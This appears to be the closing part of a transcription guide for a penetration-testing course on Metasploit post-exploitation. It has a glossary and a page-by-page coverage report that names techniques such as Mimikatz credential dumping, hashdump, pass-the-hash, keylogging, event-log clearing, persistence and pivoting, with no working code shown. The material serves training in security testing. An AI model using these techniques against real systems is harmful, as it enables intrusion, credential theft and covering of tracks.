
**LSASS.** The Local Security Authority Subsystem Service. It creates tokens
and holds credential material in memory.

**Loot.** The table and directory where modules store the files they produce,
under `/root/.msf4/loot/`.

**Meterpreter.** An in-memory payload that gives an interactive command
interpreter with its own command set.

**Mimikatz.** A Windows credential extraction tool by Benjamin Delpy.

**MSV.** The Mimikatz collector that reads NTLM and SHA1 hashes from LSASS
memory.

**NTLM hash.** The hash Windows uses for NTLM authentication. Pass-the-hash
replays it.

**Pass-the-hash.** Authenticating with an NTLM hash instead of the password.

**Persistence.** Techniques that keep access across restarts and credential
changes.

**Pivoting.** Using a compromised host to reach systems on its private
network.

**portfwd.** A Meterpreter command that opens a local port and relays it
through the session.

**Post exploitation.** Everything done after initial access: enumerate,
escalate, dump, persist, pivot, clear.

**PsExec.** A Windows administration tool, and an MSF module, that runs a
service to execute a payload.

**RID.** The relative identifier, the last part of a SID. 500 is
Administrator.

**Roxy-WI.** A web interface for managing HAProxy, Nginx, and Apache. It has
a command injection flaw.

**rsync.** A file synchronisation tool. Its daemon on port 873 publishes
module names before authentication.

**SAM.** The Security Account Manager database. It stores local account
hashes, encrypted with the SysKey.

**Samba.** The Linux implementation of SMB. Version 3.5.0 introduced the
library load flaw.

**SeAssignPrimaryToken.** A privilege that allows a process to attach an
existing token.

**SeCreateToken.** A privilege that allows a process to create an arbitrary
token.

**SeImpersonatePrivilege.** A privilege that allows a process to run as
another user.

**SMEP and SMAP.** CPU features that stop the kernel from executing or
reading user-space memory.

**SysKey.** The boot key that encrypts the SAM database.

**UAC.** User Account Control. It gives an administrator a filtered token and
asks for consent before elevation.

**Unshadowing.** Merging `/etc/passwd` and `/etc/shadow` into one file for a
password cracker.

**vsftpd.** An FTP server for Unix-like systems. Version 2.3.4 shipped with a
backdoor.

**WDigest.** The Windows credential cache that used to hold plaintext
passwords. Disabled by default on modern versions.

**Yama.** A Linux Security Module that restricts `ptrace`.

## 9. Coverage Report

### Page map

| Page | Content | Block |
|---|---|---|
| 1 | FTP theory, vsftpd backdoor | 3.1 |
| 2 | services, vulns, analyze error | 3.1 |
| 3 | shell_to_meterpreter run, sessions; Samba theory | 3.1, 3.2 |
| 4 | Samba run; shell_to_meterpreter options | 3.1, 3.2 |
| 5 | nmap, check, exploit, id | 3.2 |
| 6 | SSH theory, libssh options, run, sessions | 3.3 |
| 7 | SMTP theory, Haraka options | 3.4 |
| 8 | Haraka commands and run | 3.4 |
| 9 | CTF brief, nmap target1 | 3.5 |
| 10 | nc banner, rsync module list, modules_list | 3.5 |
| 11 | rsync pull and files; nmap target2 | 3.5, 3.6 |
| 12 | http-enum, login page | 3.6 |
| 13 | roxy_wi_exec, LHOST fix, ls | 3.6 |
| 14 | cron flag; post exploitation theory | 3.6, 3.7 |
| 15 | Meterpreter theory, sessions, sessions -h | 3.8 |
| 16 | cat, edit, download, checksum, getenv | 3.9 |
| 17 | search by directory and pattern | 3.9 |
| 18 | lcd, lls, pwd, upload | 3.9 |
| 19 | sessions -u; Windows post theory, workspace | 3.10, 3.11 |
| 20 | nmap, getsystem, hashdump fail, show_mount | 3.11 |
| 21 | enum_logged_on_users, enum_applications | 3.11 |
| 22 | loot, enum_av_excluded, enum_patches | 3.12 |
| 23 | enum_shares; UAC theory and dialog | 3.12, 3.13 |
| 24 | workspace, db_nmap, HFS session, getsystem fail | 3.13 |
| 25 | getprivs, shell, net users, net localgroup | 3.13 |
| 26 | bypassuac options, x86 error, success | 3.14 |
| 27 | sysinfo, getuid, getsystem; token theory | 3.14, 3.15 |
| 28 | token levels; three privileges | 3.15, 3.16 |
| 29 | Incognito theory; sysinfo, getuid, getprivs | 3.16, 3.17 |
| 30 | hashdump fail, cd denied, incognito, migrate | 3.17 |
| 31 | Mimikatz theory, scan, search, use | 3.18 |
| 32 | target, exploit, pgrep lsass, migrate, creds_all | 3.18, 3.19 |
| 33 | lsa_dump_sam, lsa_dump_secrets | 3.19 |
| 34 | pass-the-hash theory and run; persistence theory | 3.20, 3.21 |
| 35 | setg, db_nmap, sysinfo, search persistence | 3.21 |
| 36 | persistence_service options, payload error, success | 3.22 |
| 37 | multi/handler, session 3; RDP theory | 3.22, 3.23 |
| 38 | banner, workspace, db_nmap, search enable_rdp | 3.23 |
| 39 | net users, net user, xfreerdp; keylogging theory | 3.23, 3.24 |
| 40 | sysinfo, getuid, pgrep explorer, migrate | 3.24 |
| 41 | keyscan_start, keyscan_dump, keyscan_stop | 3.24 |
| 42 | event log theory; sysinfo, shell, net user | 3.25 |
| 43 | clearev; pivoting theory | 3.25, 3.26 |
| 44 | pivoting diagram | 3.26 |
| 45 | banner, workspace, db_nmap, ipconfig, autoroute | 3.26 |
| 46 | sessions -n, portscan, portfwd, db_nmap; bind options | 3.27 |
| 47 | bind exploit, session 2; Linux post theory, scan | 3.27, 3.28 |
| 48 | sessions -u, sysinfo, getuid, shell | 3.28 |
| 49 | search enum_configs, loot, cat; enum_network | 3.28 |
| 50 | enum_protections, enum_system, checkcontainer | 3.29 |
| 51 | Linux privesc theory, ps aux, check-down | 3.30 |
| 52 | chkrootkit -V, search, exploit; hashdump theory | 3.30, 3.31 |
| 53 | hashdump unknown, post hashdump, loot | 3.31 |
| 54 | passwd root, useradd alexis; persistence theory | 3.32 |
| 55 | useradd ftp, groups, usermod, cat passwd | 3.32 |
| 56 | search persistence, apt module options | 3.33 |
| 57 | payload error, service_persistence options | 3.33 |
| 58 | sshkey_persistence info; Armitage theory | 3.33, 3.34 |
| 59 | Armitage GUI | 3.34 |

### [UNCLEAR] items

1. **Page 2, `analyze` backtrace.** The first frame is clipped at the right
   edge and reads `cmd_an`. It is completed as `cmd_analyze` from the frame
   below it. Best reading: the error is in `cmd_analyze` at line 49.
   Uncertain.
2. **Page 3, `shell_to_meterpreter` error.** The base64 stager inside the
   error message is elided with `...`. It is a single blob over 1000
   characters and adds nothing to the technique.
3. **Page 16, `edit flag1`.** The editor opens below the visible area, so the
   editor itself is not shown. Only the command is captured.
4. **Page 18, upload progress.** The line reads `Uploaded -1.00 B of 2.73 KiB
   (-0.04%)`. The negative values are a Meterpreter display quirk, not an
   OCR error. Reproduced as printed.
5. **Page 22, loot paths.** Each path wraps onto a second console line. The
   halves are joined in this guide.
6. **Page 23, `enum_shares`.** The capture ends at `[*] Name: print$`. The
   rest of the share list is below the visible area.
7. **Page 31, `badblue_passthru` options.** The `show options` output is
   below the visible area. The options table is not captured.
8. **Page 33, LSA secret hex.** The `DPAPI_SYSTEM` and `NL$KM` values are
   normalized for the `0`/`O`, `1`/`l`, `8`/`B`, and `6`/`G` glyph ambiguity.
   The byte count and structure are certain; individual nibbles are
   best-effort.
9. **Page 35, persistence search.** The capture is cropped on the left, so
   the `msf6 >` prompts are missing. The module names are restored in full
   from the descriptions.
10. **Page 38, `enable_rdp`.** The capture ends with the `use` command and a
    half-typed next line. The module's own run output is not shown.
11. **Page 49, `searchenum_configs`.** The typo is in the capture and the
    console waited for input until `^C`. The `enum_network` options table is
    cut off after `show options`.
12. **Page 50, `enum_protections`.** The capture starts mid-output, so the
    module header above `Basic options` is cut off.
13. **Page 52, `whoami`.** The output is below the visible area. The prompt
    is captured and the value is not.
14. **Page 59, Armitage.** The GUI is reduced to a bracketed description
    naming the module list, the five graph nodes, and the credentials table.
    Menu chrome and scrollbars are not described.

### Double-check items

1. **Page 44, `Network: 10.10.10.10/24`.** The deck prints a host address as
   a network address. Reproduced verbatim, not corrected. The intended value
   is probably 10.10.10.0/24.
2. **Page 45, `Interface 1` and `Interface 2`.** OCR read `12` and `24`
   because the block cursor sits against the digit. The pixel check confirms
   1 and 2.
3. **Page 11, `total size is 84 speedup is 0.20`.** Correct arithmetic: 84
   divided by (84 + 339) is about 0.20.
4. **Page 36, x64 payload rejected.** The module says it only supports
   staged reverse payloads, and the x64 payload is staged. The check accepts
   only the 32-bit names. Reproduced as printed.
5. **Page 47, bind session source.** The session arrow reads
   `10.2.27.1:49326 -> 10.2.27.187:4433`. The source is the pivot host, not
   the attacker. That is the pivot working.
6. **Page 52, double-handler string.** The handshake value is
   `11D5wg9247jbeNAVk`, pixel-verified.
7. **Page 53, `hashdump` unknown.** The Linux Meterpreter build has no
   `hashdump` command. The post module is the correct route.
8. **Page 55, `usermod -u 15`.** UID 15 is in the system range but is not
   root. Only UID 0 is root.
9. **Page 59, Armitage node labels.** The labels include
   `NT AUTHORITY\SYSTEM`, `XEN-XP-PATCHED`, and `XEN-2K3-FUZZ`.
10. **Page 18, `pwd` after `lcd`.** `pwd` prints `/app`, the target
    directory, because `lcd` only changes the local side. That is correct
    behaviour, not a capture error.

### Coverage confirmation

All 59 pages are covered, and all 124 embedded screenshots are accounted for.
The 34 blocks follow page order. Every command, option table, hash, flag,
path, and session line in the transcription appears in exactly one block,
except where a page carries two topics and the map lists both.

Long console lines are wrapped at a space to fit the page width. The capture
prints each of them on one line. Wide console tables are shown with the empty
columns removed and the padding reduced, and the affected blocks say so.

Nothing from the screenshots is skipped. Where a capture is cut off, the
block says so and the [UNCLEAR] list repeats it. Where the deck and the
capture disagree, the capture wins and the disagreement is listed under
double-check.
